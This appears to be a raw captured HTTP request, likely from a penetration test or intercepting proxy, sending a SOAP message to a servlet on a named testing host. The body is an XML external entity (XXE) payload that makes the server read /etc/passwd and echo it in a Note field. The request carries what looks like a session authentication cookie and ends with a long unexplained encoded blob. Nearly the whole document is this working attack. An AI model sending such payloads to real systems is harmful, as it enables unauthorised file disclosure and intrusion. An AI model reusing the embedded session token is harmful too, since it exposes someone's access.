POST /servlet/imomsg_servlet/ HTTP/1.1
User-Agent: Mozilla/4.0 (compatible; MSIE 6.0;)
Content-Type: text/xml
Accept: text/xml
Cookie: Auth=QkQ0LjAAAAAD+AwIrBDF+cVEusVXYSrPMzO6vjuv4B8kLLqGe3wJtXlwVpRSXOw/15wYW4KLkB89WVRk3foZaUIVexlDBQFMvV4KLR70oeMNbRXSxoDVtrJk9IDy1ZtRW6LQmrBe01Z5QxsoL3Ng4+6z/JyiZtLSs5SSPWSHxPmBfagEANCtjKY6cPmYCyCIUR5d9SIIwjEERw==;Path=/;secure
SOAPAction: ""
Host: secure-passport-uat-ny.ms.com
Content-Length: 245
Accept-Encoding: gzip, deflate, br
Connection: keep-alive

<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/">
  <s:Body>
    <QueryProfileRequest>
      <Note>&xxe;</Note>
    </QueryProfileRequest>
  </s:Body>
</s:Envelope>


secure-passport-uat-ny.ms.com



FMC42HKgkEkfjkRWQsxFxMaHGyflc2xJwX8Sw+sL7YCvYAn2zh0uJgyNCeXgl5TxyLYuYjftoAleTLZb59nFLKAIoRJmoFxHum2mcCK2JP7BCyZ6A1ukRsvHH0P8haooPPeoVshLl+JfVO+XwuPGEu/8Th6WvnFXrPWnoM8yCq6xbPfFscPn7C9jXEInelRrJpUnXVJhns/mdq2X0XmInwpLTsdjsC3/Gzk4HJGexVyqdzkj59aTSrG47phX04ECW+aToGypj1BSwyNIi1zA4qKXOlNvEFmhwJmx/R9xDAvgmUG/UjdwR4eWLT3JnFT+PjZCyDmBn0CTq4PyQiga7JHUL3jk3VpLmmnBHJ42HW4MVtt491YM0T3XYmy1q2MQ7LUd4xaVZO9CbHC0BZZ5/lUx1YKFRC7T6qHIYIZjhp5awAh9nQJWTuNT9tTWoq9bIFy72RSkjmrULmSN9tL4kARgKIU8+rIywbvOzU5elB5BOoKR0fZieeco6WTLlCGlijKx2uKB7NGIHL60Is/Gq/ptNLoCJkeJ5nRcKWF92Ly43JaEQ7pRdqfjdHsK9o5lq0Dyv+i6bNsnk/SZF5C5dBDJ/R2+/GZ3QTT+EU5YGsxio/gOA9LngeXJ9PxAbUNBzQl9B0rFRjhqTQp9Y0mQTJGfs7RphnN/RElQpLcD2T5wc46Mhi5owGZy56ixcEYgbwX8JKzsJFxb4rkZ7/ly+xJehWVTfjQYf67xg5aS4jGv3YffVE1aSFgLzoyhgFilAD+xUz5QLBkL45lF1USDQPcxQkdxvva5